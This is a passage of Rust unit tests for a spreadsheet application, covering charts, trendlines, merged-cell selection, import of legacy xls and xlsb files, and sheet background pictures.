    assert_eq!((r["removed"].clone(), r["remaining"].clone()), (json!(1), json!(2)));
    assert!(s.execute("data.removeDuplicates", json!({"range": "A1:XFD1048576", "header": false})).is_ok());
}

#[test]
fn whole_columns_and_rows_ignore_merges_but_cell_ranges_take_them_whole() {
    // As in Excel: a merged A2:C2 doesn't widen a click on column B's header to A:C, nor a
    // merged B2:B4 a click on row 3's header to rows 2:4; a cell range still takes them whole.
    let mut s = s();
    s.execute("home.mergeCenter", json!({"range": "A2:C2"})).unwrap();
    s.execute("home.mergeCenter", json!({"range": "E2:E4"})).unwrap();
    let sel = |s: &mut Session, range: &str| s.execute("selection.set", json!({"range": range})).unwrap()["selection"].clone();
    assert_eq!(sel(&mut s, "B:B"), "B:B");
    assert_eq!(sel(&mut s, "A:B"), "A:B");
    assert_eq!(sel(&mut s, "3:3"), "3:3");
    assert_eq!(sel(&mut s, "B1:B3"), "A1:C3");
    assert_eq!(sel(&mut s, "E3"), "E2:E4");
}

#[test]
fn parity_counts() {
    let (done, total) = crate::catalog::parity();
    assert!(total > 250);
    assert!(done > 150, "parity {done}/{total}");
}

#[test]
fn switch_row_column_on_a_chart_read_from_a_file() {
    let mut s = s();
    s.execute(
        "range.setValues",
        json!({"range": "A1", "values": [["", "North", "South", "East", "West"], ["Mon", 10, 14, 9, 12], ["Tue", 12, 15, 11, 14], ["Wed", 14, 16, 10, 11], ["Thu", 11, 13, 8, 9], ["Fri", 9, 12, 7, 11], ["Sat", 11, 15, 10, 14]]}),
    )
    .unwrap();
    s.execute("insert.chart", json!({"type": "column", "range": "A1:E7"})).unwrap();
    let r = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let b64 = r["base64"].as_str().unwrap().to_string();
    s.execute("file.open", json!({"name": "x.xlsx", "base64": b64})).unwrap();
    let chart = |s: &Session| s.doc().unwrap().wb.active().unwrap().charts[0].clone();
    assert_eq!((chart(&s).source, chart(&s).series.len()), (None, 4));
    s.execute("chart.switchRowColumn", json!({})).unwrap();
    let c = chart(&s);
    assert!(c.by_rows);
    assert_eq!(c.source.as_deref(), Some("Sheet1!A1:E7"));
    assert_eq!(c.series.len(), 6);
    assert_eq!(c.series[0].name.as_deref(), Some("Sheet1!$A$2"));
    assert_eq!(c.series[0].categories.as_deref(), Some("Sheet1!$B$1:$E$1"));
    assert_eq!(c.series[0].values, "Sheet1!$B$2:$E$2");
    s.execute("chart.switchRowColumn", json!({})).unwrap();
    assert_eq!(chart(&s).series.len(), 4);
}

#[test]
fn chart_trendlines_are_added_saved_and_removed() {
    use gridcraft_model::TrendlineKind;
    let mut s = s();
    chart_data(&mut s);
    s.execute("insert.chart", json!({"type": "line", "range": "A1:E7"})).unwrap();
    let chart = |s: &Session| s.doc().unwrap().wb.active().unwrap().charts[0].clone();
    s.execute("chart.addElement", json!({"element": "trendline", "series": 1, "type": "linearForecast", "displayEquation": true})).unwrap();
    s.execute("chart.addElement", json!({"element": "trendline", "series": 1, "type": "polynomial", "order": 9})).unwrap();
    s.execute("chart.addElement", json!({"element": "trendline", "series": 3, "type": "movingAverage", "period": 3})).unwrap();
    let c = chart(&s);
    assert!(c.series[0].trendlines.is_empty());
    let t = &c.series[1].trendlines;
    assert_eq!((t.len(), t[0].kind, t[0].forward, t[0].display_equation), (2, TrendlineKind::Linear, 2.0, true));
    assert_eq!(t[1].kind, TrendlineKind::Polynomial(6), "order clamps to Excel's 2..6");
    assert_eq!(c.series[3].trendlines[0].kind, TrendlineKind::MovingAverage(3));
    let info = s.execute("document.inspect", json!({})).unwrap();
    assert_eq!(info["sheets"][0]["charts"][0]["trendlines"], json!(["Linear", "Polynomial(6)", "MovingAverage(3)"]));
    assert!(s.execute("chart.addElement", json!({"element": "trendline", "series": 9})).is_err());
    assert!(s.execute("chart.addElement", json!({"element": "trendline", "type": "cubic"})).is_err());
    reopen(&mut s);
    let after = chart(&s);
    assert_eq!(after.series[1].trendlines, c.series[1].trendlines);
    assert_eq!(after.series[3].trendlines, c.series[3].trendlines);
    s.execute("chart.addElement", json!({"element": "trendline", "on": false})).unwrap();
    assert!(chart(&s).series.iter().all(|se| se.trendlines.is_empty()));
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(chart(&s).series[1].trendlines.len(), 2);
}

#[test]
fn trendlines_are_refused_on_charts_that_cannot_show_them() {
    let mut s = s();
    chart_data(&mut s);
    s.execute("insert.chart", json!({"type": "pie", "range": "A1:B7"})).unwrap();
    assert!(s.execute("chart.addElement", json!({"element": "trendline"})).is_err());
    assert!(s.doc().unwrap().wb.active().unwrap().charts[0].series[0].trendlines.is_empty());
}

#[test]
fn switch_row_column_with_whole_column_refs_is_bounded() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["", "North", "South"], ["Mon", 10, 14], ["Tue", 12, 15], ["Wed", 14, 16]]}))
        .unwrap();
    s.execute("insert.chart", json!({"type": "column", "range": "A1:C4"})).unwrap();
    // As read from a file: no source block, series over whole columns.
    let whole = |s: &mut Session| {
        let c = &mut std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap().charts[0];
        c.source = None;
        c.by_rows = false;
        c.series.truncate(2);
        for (i, col) in ["B", "C"].iter().enumerate() {
            c.series[i].name = None;
            c.series[i].categories = Some("Sheet1!$A:$A".into());
            c.series[i].values = format!("Sheet1!${col}:${col}");
        }
    };
    whole(&mut s);
    s.execute("chart.switchRowColumn", json!({})).unwrap();
    let c = s.doc().unwrap().wb.active().unwrap().charts[0].clone();
    assert!(c.by_rows);
    // Clipped to the used rows, not a million series.
    assert_eq!(c.series.len(), 3);
    // A used range that is itself enormous is refused rather than charted.
    s.execute("cell.set", json!({"cell": "C1048576", "input": "1"})).unwrap();
    whole(&mut s);
    assert!(s.execute("chart.switchRowColumn", json!({})).is_err());
    assert_eq!(s.doc().unwrap().wb.active().unwrap().charts[0].series.len(), 2);
}

#[test]
fn switch_row_column_follows_inserted_and_deleted_lines() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["", "Q1", "Q2"], ["North", 1, 2], ["South", 3, 4]]})).unwrap();
    s.execute("insert.chart", json!({"range": "A1:C3", "type": "column", "at": "F1"})).unwrap();
    s.execute("home.insertRows", json!({"rows": "1:1"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().charts[0].source.as_deref(), Some("Sheet1!A2:C4"));
    s.execute("chart.switchRowColumn", json!({})).unwrap();
    let c = s.doc().unwrap().wb.active().unwrap().charts[0].clone();
    let values: Vec<&str> = c.series.iter().map(|x| x.values.as_str()).collect();
    assert_eq!(values, ["Sheet1!$B$3:$C$3", "Sheet1!$B$4:$C$4"]);
    let names: Vec<Option<&str>> = c.series.iter().map(|x| x.name.as_deref()).collect();
    assert_eq!(names, [Some("Sheet1!$A$3"), Some("Sheet1!$A$4")]);
    assert_eq!(c.series[0].categories.as_deref(), Some("Sheet1!$B$2:$C$2"));
    // Columns shift the source too.
    s.execute("home.insertColumns", json!({"cols": "A:A"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().charts[0].source.as_deref(), Some("Sheet1!B2:D4"));
    // Deleting the whole block leaves no stale source behind.
    s.execute("home.deleteRows", json!({"rows": "2:4"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().charts[0].source, None);
}

/// Sets the first chart's source on Sheet1 as a file might have left it.
fn set_chart_source(s: &mut Session, source: &str) {
    let wb = std::sync::Arc::make_mut(&mut s.active_mut().unwrap().wb);
    wb.sheet_mut(0).unwrap().charts[0].source = Some(source.into());
}

#[test]
fn a_chart_source_already_broken_survives_an_unrelated_edit() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["", "Q1", "Q2"], ["North", 1, 2], ["South", 3, 4]]})).unwrap();
    s.execute("insert.chart", json!({"range": "A1:C3", "type": "column", "at": "F1"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Rate", "refersTo": "=Sheet1!$A$1"})).unwrap();
    set_chart_source(&mut s, "#REF!");
    // A series reads the name, so the rename rewrites this chart; the source it doesn't use is
    // left broken as it was.
    let wb = std::sync::Arc::make_mut(&mut s.active_mut().unwrap().wb);
    wb.sheet_mut(0).unwrap().charts[0].series[0].values = "=Rate".into();
    s.execute("formulas.defineName", json!({"name": "Fee", "oldName": "Rate", "refersTo": "=Sheet1!$A$1"})).unwrap();
    let chart = s.doc().unwrap().wb.sheet(0).unwrap().charts[0].clone();
    assert_eq!(chart.series[0].values, "=Fee");
    assert_eq!(chart.source.as_deref(), Some("#REF!"));
}

#[test]
fn deleting_a_chart_source_sheet_drops_the_source() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["", "Q1", "Q2"], ["North", 1, 2], ["South", 3, 4]]})).unwrap();
    s.execute("insert.chart", json!({"range": "A1:C3", "type": "column", "at": "F1"})).unwrap();
    s.execute("home.insertSheet", json!({})).unwrap();
    set_chart_source(&mut s, "Sheet2!A1:C3");
    // The edit breaks the source, so it goes.
    s.execute("home.deleteSheet", json!({"sheet": "Sheet2"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.sheet(0).unwrap().charts[0].source, None);
}

#[test]
fn ink_strokes_and_ink_to_shape() {
    let mut s = s();
    // A rough closed box.
    let pts: Vec<[f64; 2]> = vec![[100.0, 100.0], [200.0, 102.0], [201.0, 180.0], [99.0, 181.0], [101.0, 104.0]];
    s.execute("draw.stroke", json!({"points": pts})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap().clone();
    assert_eq!(sh.shapes.len(), 1);
    assert_eq!(sh.shapes[0].kind, gridcraft_model::ShapeKind::Ink);
    let r = s.execute("draw.inkToShape", json!({})).unwrap();
    assert_eq!(r["kind"], "Rectangle");
    // An open stroke becomes a line.
    s.execute("draw.stroke", json!({"points": [[0.0, 0.0], [50.0, 10.0], [120.0, 30.0]]})).unwrap();
    assert_eq!(s.execute("draw.inkToShape", json!({})).unwrap()["kind"], "Line");
    assert!(s.execute("draw.stroke", json!({"points": [[1.0, 1.0]]})).is_err());
}

#[test]
fn xlsb_import_keeps_cached_values_and_reports_limits() {
    let bytes = xlsb_fixture();
    assert_eq!(gridcraft_xlsx::sniff(&bytes), gridcraft_xlsx::Format::Xlsb);
    for name in ["source.xlsb", "source.xlsx"] {
        let mut s = s();
        let r = s.execute("file.open", json!({"name": name, "base64": crate::io::base64_encode(&bytes)})).unwrap();
        assert!(!r["warnings"].as_array().unwrap().is_empty());
        assert!(s.take_ui_requests().iter().any(|r| matches!(r, crate::UiRequest::Message(_))));
        assert!(s.doc().unwrap().path.is_none());
        assert!(s.doc().unwrap().display_title().ends_with(".xlsx"));
        assert_eq!(v(&s, "A1"), Value::Number(42.0));
        assert_eq!(v(&s, "B1"), Value::from("Original data"));
        assert_eq!(
            s.doc().unwrap().wb.active().unwrap().cell(CellRef::parse("A1").unwrap()).unwrap().formula.as_ref().map(|f| f.text.as_str()),
            Some("42")
        );
        s.execute("cell.set", json!({"cell": "B1", "input": "Changed"})).unwrap();
        assert_eq!(v(&s, "A1"), Value::Number(42.0));
        let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
        s.execute("file.open", json!({"name": "imported.xlsx", "base64": saved["base64"]})).unwrap();
        assert_eq!(v(&s, "A1"), Value::Number(42.0));
    }
}

#[test]
#[cfg(not(target_arch = "wasm32"))]
fn xlsb_import_never_reuses_source_as_save_target() {
    let nonce = unique_nonce();
    let dir = std::env::temp_dir().join(format!("gridcraft-xlsb-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let bytes = xlsb_fixture();
    for name in ["source.xlsb", "disguised.xlsx"] {
        let path = dir.join(name);
        std::fs::write(&path, &bytes).unwrap();
        let mut s = s();
        s.execute("file.open", json!({"path": path})).unwrap();
        s.take_ui_requests();
        s.execute("cell.set", json!({"cell": "A1", "input": "43"})).unwrap();
        s.execute("file.save", json!({})).unwrap();
        assert!(s.take_ui_requests().iter().any(|r| matches!(r, crate::UiRequest::Dialog(name, _) if name == "saveAs")));
        assert_eq!(std::fs::read(&path).unwrap(), bytes);
        assert!(s.execute("file.saveAs", json!({"path": dir.join("source.xlsb")})).is_err());
        assert!(s.execute("file.saveBytes", json!({"format": "xlsb"})).is_err());
        let output = dir.join("converted.xlsx");
        s.execute("file.saveAs", json!({"path": output})).unwrap();
        assert!(!s.doc().unwrap().is_dirty());
        assert_eq!(std::fs::read(&path).unwrap(), bytes);
        s.execute("file.open", json!({"name": "converted.xlsx", "base64": crate::io::base64_encode(&std::fs::read(output).unwrap())})).unwrap();
        assert_eq!(v(&s, "A1"), Value::Number(43.0));
    }
    std::fs::remove_dir_all(dir).unwrap();
}

/// A one-sheet Excel 97-2003 workbook ([MS-CFB] container, [MS-XLS] BIFF8 stream) built in code:
/// A1 = 42 and A2 = `A1*2` with its cached result.
fn xls_fixture() -> Vec<u8> {
    fn rec(id: u16, payload: &[u8]) -> Vec<u8> {
        [&id.to_le_bytes()[..], &(payload.len() as u16).to_le_bytes(), payload].concat()
    }
    let bof = |dt: u16| rec(0x0809, &[&0x0600u16.to_le_bytes()[..], &dt.to_le_bytes(), &[0; 12]].concat());
    let sheet = [
        bof(0x0010),
        rec(0x0203, &[&[0u8, 0, 0, 0, 0, 0][..], &42f64.to_le_bytes()].concat()),
        rec(0x0006, &[&[1u8, 0, 0, 0, 0, 0][..], &84f64.to_le_bytes(), &[0; 6], &[9, 0, 0x44, 0, 0, 0, 0xC0, 0x1E, 2, 0, 0x05]].concat()),
        rec(0x000A, &[]),
    ]
    .concat();
    let globals = |pos: u32| [bof(0x0005), rec(0x0085, &[&pos.to_le_bytes()[..], &[0, 0, 3, 0], b"Old"].concat()), rec(0x000A, &[])].concat();
    let stream = [globals(globals(0).len() as u32), sheet].concat();
    // Sectors: 0 FAT, 1 directory, 2 mini FAT, 3 mini stream container.
    let mut b = vec![0u8; 512 * 5];
    let mut put = |at: usize, v: &[u8]| b[at..at + v.len()].copy_from_slice(v);
    put(0, &[0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]);
    put(26, &3u16.to_le_bytes());
    // The byte order mark [MS-CFB] 2.2 requires; craft-cfb refuses a header without it.
    put(28, &0xFFFEu16.to_le_bytes());
    put(30, &9u16.to_le_bytes());
    put(32, &6u16.to_le_bytes());
    put(44, &1u32.to_le_bytes());
    put(48, &1u32.to_le_bytes());
    put(56, &4096u32.to_le_bytes());
    put(60, &2u32.to_le_bytes());
    put(64, &1u32.to_le_bytes());
    put(68, &0xFFFF_FFFEu32.to_le_bytes());
    for i in 1..109 {
        put(76 + i * 4, &0xFFFF_FFFFu32.to_le_bytes());
    }
    for (i, v) in [0xFFFF_FFFDu32, 0xFFFF_FFFE, 0xFFFF_FFFE, 0xFFFF_FFFE].iter().enumerate() {
        put(512 + i * 4, &v.to_le_bytes());
    }
    for i in 4..128 {
        put(512 + i * 4, &0xFFFF_FFFFu32.to_le_bytes());
    }
    let minis = stream.len().div_ceil(64);
    for i in 0..128 {
        let next = if i + 1 < minis {
            i as u32 + 1
        } else if i + 1 == minis {
            0xFFFF_FFFE
        } else {
            0xFFFF_FFFF
        };
        put(512 * 3 + i * 4, &next.to_le_bytes());
    }
    let entry = |k: usize, name: &str, kind: u8, child: u32, start: u32, size: u32, put: &mut dyn FnMut(usize, &[u8])| {
        let at = 512 * 2 + k * 128;
        let units: Vec<u8> = name.encode_utf16().flat_map(u16::to_le_bytes).collect();
        put(at, &units);
        put(at + 64, &(units.len() as u16 + 2).to_le_bytes());
        put(at + 66, &[kind, 1]);
        put(at + 68, &[0xFF; 8]);
        put(at + 76, &child.to_le_bytes());
        put(at + 116, &start.to_le_bytes());
        put(at + 120, &size.to_le_bytes());
    };
    entry(0, "Root Entry", 5, 1, 3, 512, &mut put);
    entry(1, "Workbook", 2, 0xFFFF_FFFF, 0, stream.len() as u32, &mut put);
    put(512 * 4, &stream);
    b
}

#[test]
fn xls_import_keeps_formulas_and_never_saves_back_to_xls() {
    let bytes = xls_fixture();
    assert_eq!(gridcraft_xlsx::sniff(&bytes), gridcraft_xlsx::Format::Xls);
    let mut s = s();
    let r = s.execute("file.open", json!({"name": "legacy.xls", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    assert!(r["warnings"][0].as_str().unwrap().contains("97-2003"));
    assert_eq!(r["sheets"], json!(["Old"]));
    let d = s.doc().unwrap();
    assert!(d.path.is_none());
    assert_eq!(d.display_title(), "legacy (imported).xlsx");
    assert_eq!(v(&s, "A2"), Value::Number(84.0));
    // The formula is live: editing its input recalculates it.
    s.execute("cell.set", json!({"cell": "A1", "input": "50"})).unwrap();
    assert_eq!(v(&s, "A2"), Value::Number(100.0));
    assert!(s.execute("file.saveBytes", json!({"format": "xls"})).is_err());
    assert!(s.execute("file.saveBytes", json!({"format": "xlsx"})).is_ok());
}

#[test]
fn xls_formulas_calculate_with_legacy_implicit_intersection() {
    // Data!A1 = 11, B1:G1 = 1, A2 = 5, A3 = 7. Report!B1:G1 are filled, so a formula in Report!A1
    // that spilled would show #SPILL!. Every cached result is 0, so the values below are GridCraft's.
    fn rec(id: u16, payload: &[u8]) -> Vec<u8> {
        [&id.to_le_bytes()[..], &(payload.len() as u16).to_le_bytes(), payload].concat()
    }
    let u16s = |v: &[u16]| v.iter().flat_map(|x| x.to_le_bytes()).collect::<Vec<u8>>();
    let bof = |dt: u16| rec(0x0809, &[&0x0600u16.to_le_bytes()[..], &dt.to_le_bytes(), &[0; 12]].concat());
    let number = |r: u16, c: u16, n: f64| rec(0x0203, &[&u16s(&[r, c, 0])[..], &n.to_le_bytes()].concat());
    let formula = |r: u16, c: u16, rgce: &[u8]| {
        rec(0x0006, &[&u16s(&[r, c, 0])[..], &0f64.to_le_bytes(), &[0; 6], &(rgce.len() as u16).to_le_bytes(), rgce].concat())
    };
    let area3d = |r0: u16, r1: u16, c0: u16, c1: u16| [&[0x3Bu8, 0, 0][..], &u16s(&[r0, r1, c0, c1])].concat();
    let a2a3 = area3d(1, 2, 0, 0);
    let mut data = bof(0x0010);
    data.extend([number(0, 0, 11.0), number(1, 0, 5.0), number(2, 0, 7.0)].concat());
    (1..7).for_each(|c| data.extend(number(0, c, 1.0)));
    data.extend(rec(0x000A, &[]));
    let mut report = bof(0x0010);
    (1..7).for_each(|c| report.extend(number(0, c, 0.0)));
    // A1 = Data!A1:G1; B2 = Data!$A$2:$A$3*10; C2 = SQRT(Data!$A$2:$A$3) (row 2: SQRT(5));
    // H1 = {SUM(Data!$A$2:$A$3*2)}, a one-cell Ctrl+Shift+Enter array.
    let cse = [&a2a3[..], &[0x1E, 2, 0, 0x05, 0x22, 1, 4, 0]].concat();
    report.extend(formula(0, 0, &area3d(0, 0, 0xC000, 6 | 0xC000)));
    report.extend(formula(1, 1, &[&a2a3[..], &[0x1E, 10, 0, 0x05]].concat()));
    report.extend(formula(1, 2, &[&a2a3[..], &[0x21, 20, 0]].concat()));
    report.extend(formula(0, 7, &[1, 0, 0, 7, 0]));
    report.extend(rec(0x0221, &[&u16s(&[0, 0])[..], &[7, 7], &[0; 6], &(cse.len() as u16).to_le_bytes(), &cse].concat()));
    report.extend(rec(0x000A, &[]));
    let boundsheet = |pos: u32, name: &str| rec(0x0085, &[&pos.to_le_bytes()[..], &[0, 0, name.len() as u8, 0], name.as_bytes()].concat());
    let globals = |p1: u32, p2: u32| {
        [
            bof(0x0005),
            boundsheet(p1, "Data"),
            boundsheet(p2, "Report"),
            rec(0x01AE, &u16s(&[2, 0x0401])),
            rec(0x0017, &u16s(&[1, 0, 0, 0])),
            rec(0x000A, &[]),
        ]
        .concat()
    };
    let p1 = globals(0, 0).len() as u32;
    let stream = [globals(p1, p1 + data.len() as u32), data, report].concat();
    let bytes = gridcraft_xlsx::testing::compound_file(&[("Workbook", &stream)]);

    let mut s = s();
    s.execute("file.open", json!({"name": "legacy.xls", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    s.execute("formulas.calculateNow", json!({})).unwrap();
    let report = |s: &Session, a1: &str| s.doc().unwrap().wb.sheets[1].value(CellRef::parse(a1).unwrap());
    assert_eq!(report(&s, "A1"), Value::Number(11.0));
    assert_eq!(report(&s, "B2"), Value::Number(50.0));
    assert_eq!(report(&s, "C2"), Value::Number(5f64.sqrt()));
    assert_eq!(report(&s, "H1"), Value::Number(24.0));
    // Nothing spilled out of A1 or B2.
    assert_eq!(report(&s, "B1"), Value::Number(0.0));
    assert_eq!(report(&s, "B3"), Value::Empty);
    // Saved as .xlsx, the formulas carry no dynamic-array metadata.
    let r = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let saved = crate::io::base64_decode(r["base64"].as_str().unwrap()).unwrap();
    let (wb, _) = gridcraft_xlsx::read_xlsx(&saved).unwrap();
    let f = |a1: &str| wb.sheets[1].cell(CellRef::parse(a1).unwrap()).and_then(|c| c.formula.clone()).unwrap();
    assert_eq!(f("A1").text, "@Data!A1:G1");
    assert_eq!((f("H1").text.as_str(), f("H1").array), ("SUM(Data!$A$2:$A$3*2)", gridcraft_core::RangeRef::parse("H1")));
    let mut sheet = String::new();
    std::io::Read::read_to_string(
        &mut zip::ZipArchive::new(std::io::Cursor::new(&saved)).unwrap().by_name("xl/worksheets/sheet2.xml").unwrap(),
        &mut sheet,
    )
    .unwrap();
    assert!(!sheet.contains("cm=") && !sheet.contains("SINGLE"), "{sheet}");
}

#[test]
fn malformed_xlsb_keeps_the_current_workbook() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "Keep me"})).unwrap();
    assert!(s.execute("file.open", json!({"name": "bad.xlsb", "base64": crate::io::base64_encode(b"not a workbook")})).is_err());
    assert_eq!(s.documents().len(), 1);
    assert_eq!(v(&s, "A1"), Value::from("Keep me"));
    assert!(s.doc().unwrap().is_dirty());
}

/// A 2×2 PNG, so objects can be injected into a workbook in tests.
fn tiny_png() -> Vec<u8> {
    let img = image::RgbaImage::from_raw(2, 2, vec![255, 0, 0, 255, 0, 255, 0, 128, 0, 0, 255, 255, 0, 0, 0, 0]).unwrap();
    let mut png = Vec::new();
    image::DynamicImage::ImageRgba8(img).write_to(&mut std::io::Cursor::new(&mut png), image::ImageFormat::Png).unwrap();
    png
}

fn add_image(s: &mut Session, cell: &str, mode: gridcraft_model::AnchorMode) -> u32 {
    let d = s.doc_mut().unwrap();
    let wb = std::sync::Arc::make_mut(&mut d.wb);
    let id = wb.next_object_id();
    wb.sheet_mut(0).unwrap().images.push(gridcraft_model::Image {
        id,
        anchor: gridcraft_model::Anchor { cell: CellRef::parse(cell).unwrap(), dx: 0.0, dy: 0.0, width: 40.0, height: 40.0, mode },
        data: tiny_png().into(),
        mime: "image/png".into(),
        alt: String::new(),
    });
    id
}

fn image_cell(s: &Session, id: u32) -> Option<CellRef> {
    s.doc().unwrap().wb.active().unwrap().images.iter().find(|i| i.id == id).map(|i| i.anchor.cell)
}

/// Page Layout › Background asks for its picture through the picture dialog, and the request
/// carries the background marker: the dialog must confirm through `pageLayout.background` again,
/// or the picture lands unmarked and `clear` cannot remove it.
#[test]
fn background_marks_the_picture_dialog_request() {
    let mut s = s();
    s.execute("pageLayout.background", json!({})).unwrap();
    let dialog = s
        .take_ui_requests()
        .into_iter()
        .find_map(|r| match r {
            crate::UiRequest::Dialog(name, params) if name == "insertPicture" => Some(params),
            _ => None,
        })
        .expect("Background asks for a picture");
    assert_eq!(dialog.get("background"), Some(&json!(true)), "{dialog}");
}

#[test]
fn background_stores_a_marked_picture_at_a1_and_clear_removes_it() {
    let mut s = s();
    s.execute("pageLayout.background", json!({"base64": crate::io::base64_encode(&tiny_png())})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert_eq!(sh.images.len(), 1);
    assert_eq!(sh.background, Some(sh.images[0].id), "the sheet names its background picture");
    assert_eq!(sh.images[0].alt, "Sheet background");
    assert_eq!(sh.images[0].anchor.cell, CellRef::parse("A1").unwrap());
    s.execute("pageLayout.background", json!({"clear": true})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().images.is_empty(), "clear removes the sheet background");
}

/// A sheet background is written as the worksheet's own `<picture>` and read back as the
/// background, not as a floating picture in the drawing.
#[test]
fn a_sheet_background_round_trips_as_the_worksheet_picture() {
    let mut s = s();
    s.execute("pageLayout.background", json!({"base64": crate::io::base64_encode(&tiny_png())})).unwrap();
    let bytes = crate::io::save_bytes(&s.doc().unwrap().wb, "book.xlsx").unwrap();
    let (wb, _) = gridcraft_xlsx::read_xlsx(&bytes).unwrap();
    let sh = wb.sheet(0).unwrap();
    let id = sh.background.expect("the background comes back");
    assert_eq!(sh.images.len(), 1, "the background is written once, as the worksheet picture: {:?}", sh.images);
    assert_eq!(sh.images[0].id, id, "the one picture is the background");
    assert!(!sh.images[0].data.is_empty(), "the picture comes back whole");
    assert!(sh.charts.is_empty());
}

/// The background is a picture the sheet names, not an object: `object.delete` refuses it by id,
/// so a client that lists the images cannot drop it behind Clear Background's back.
#[test]
fn deleting_the_background_picture_is_refused() {
    let mut s = s();
    let id = s.execute("pageLayout.background", json!({"base64": crate::io::base64_encode(&tiny_png())})).unwrap()["image"].clone();
    let r = s.execute("object.delete", json!({"kind": "image", "id": id}));
    assert!(r.is_err(), "{r:?}");
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert!(sh.background.is_some(), "the background stays");
    assert_eq!(sh.images.len(), 1);
    s.execute("pageLayout.background", json!({"clear": true})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().images.is_empty(), "Clear Background removes it");
}

/// A background wider than the grid's 16,384-pixel side limit is refused even when its bytes
/// decode and its total pixels are under the 64 MP cap.
#[test]
fn a_background_past_the_renderer_side_limit_keeps_the_previous_one() {
    let mut s = s();
    let id = s.execute("pageLayout.background", json!({"base64": crate::io::base64_encode(&tiny_png())})).unwrap()["image"].as_u64();
    let wide = image::RgbaImage::from_pixel(16_385, 1, image::Rgba([40, 120, 200, 255]));
    let mut png = Vec::new();
    image::DynamicImage::ImageRgba8(wide).write_to(&mut std::io::Cursor::new(&mut png), image::ImageFormat::Png).unwrap();
    let r = s.execute("pageLayout.background", json!({"base64": crate::io::base64_encode(&png)}));
    assert!(r.is_err(), "{r:?}");
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert_eq!(sh.background.map(u64::from), id, "the working background stays");
    assert_eq!(sh.images.len(), 1);
}

/// A protected sheet refuses Clear Background, and the background stays.
#[test]
fn clear_background_respects_sheet_protection() {
    let mut s = s();
    let id = s.execute("pageLayout.background", json!({"base64": crate::io::base64_encode(&tiny_png())})).unwrap()["image"].as_u64();
    s.execute("review.protectSheet", json!({})).unwrap();
    let r = s.execute("pageLayout.background", json!({"clear": true}));
    assert!(r.is_err(), "{r:?}");
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert_eq!(sh.background.map(u64::from), id, "the background stays on a protected sheet");
    assert_eq!(sh.images.len(), 1);
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("pageLayout.background", json!({"clear": true})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().background.is_none());
}

/// Protection is checked before the background picture is decoded: protected bytes that are not
/// an image report the protection refusal, not a decode error.
#[test]
fn a_protected_sheet_refuses_a_background_before_decoding_it() {
    let mut s = s();
    s.execute("review.protectSheet", json!({})).unwrap();
    let r = s.execute("pageLayout.background", json!({"base64": crate::io::base64_encode(b"not a picture")}));
    let e = r.expect_err("a protected sheet refuses a background").to_string();
    assert!(e.contains(crate::cmd::PROTECTED), "refused by protection, not the image decode: {e}");
    assert!(s.doc().unwrap().wb.active().unwrap().images.is_empty());
}

/// A valid JPEG with a trailing fill byte after its SOI marker is accepted as a background: the
/// decoder reads its dimensions correctly where the lightweight header scanner does not.
#[test]
fn background_accepts_a_jpeg_with_an_soi_fill_byte() {
    let mut s = s();
    let mut jpeg = Vec::new();
    image::DynamicImage::ImageRgb8(image::RgbImage::from_pixel(2, 1, image::Rgb([60, 80, 100])))
        .write_to(&mut std::io::Cursor::new(&mut jpeg), image::ImageFormat::Jpeg)
        .unwrap();
    assert_eq!(&jpeg[..2], &[0xFF, 0xD8]);
    jpeg.insert(2, 0xFF);
    s.execute("pageLayout.background", json!({"base64": crate::io::base64_encode(&jpeg)})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert_eq!(sh.images.len(), 1, "the JPEG is stored as the background");
    assert_eq!(sh.background, Some(sh.images[0].id));
}

/// The command list agents read documents every way `pageLayout.background` takes a picture.
#[test]
fn background_command_documents_the_picture_bytes() {
    let params = s().commands().into_iter().find(|c| c.id == "pageLayout.background").expect("the command is listed").params;
    for field in ["path", "base64", "mime", "clear"] {
        assert!(params.contains(field), "{field} missing from the background params: {params}");
    }
    assert!(params.contains("picture's bytes"), "the base64 meaning is documented: {params}");
}

/// Replacing a sheet background retires a picture retained in passthrough so clearing the
/// modeled replacement cannot bring the old imported background back.
#[test]
fn replacing_a_background_retires_a_retained_picture() {
    let mut s = s();
    let d = s.doc_mut().unwrap();
    let wb = std::sync::Arc::make_mut(&mut d.wb);
    let sh = std::sync::Arc::make_mut(&mut wb.sheets[0]);
    sh.preserved = Some(std::sync::Arc::new(gridcraft_model::Preserved {
        elements: vec![
            gridcraft_model::PreservedXml { slot: "picture".into(), xml: r#"<picture r:id="rId1"/>"#.into() },
            gridcraft_model::PreservedXml { slot: "oleObjects".into(), xml: "<oleObjects/>".into() },
        ],
        ..Default::default()
    }));
    let good = crate::io::base64_encode(&tiny_png());
    let bad = crate::io::base64_encode(b"not a picture");
    assert!(s.execute("pageLayout.background", json!({"base64": bad})).is_err(), "validation failure keeps the prior state");
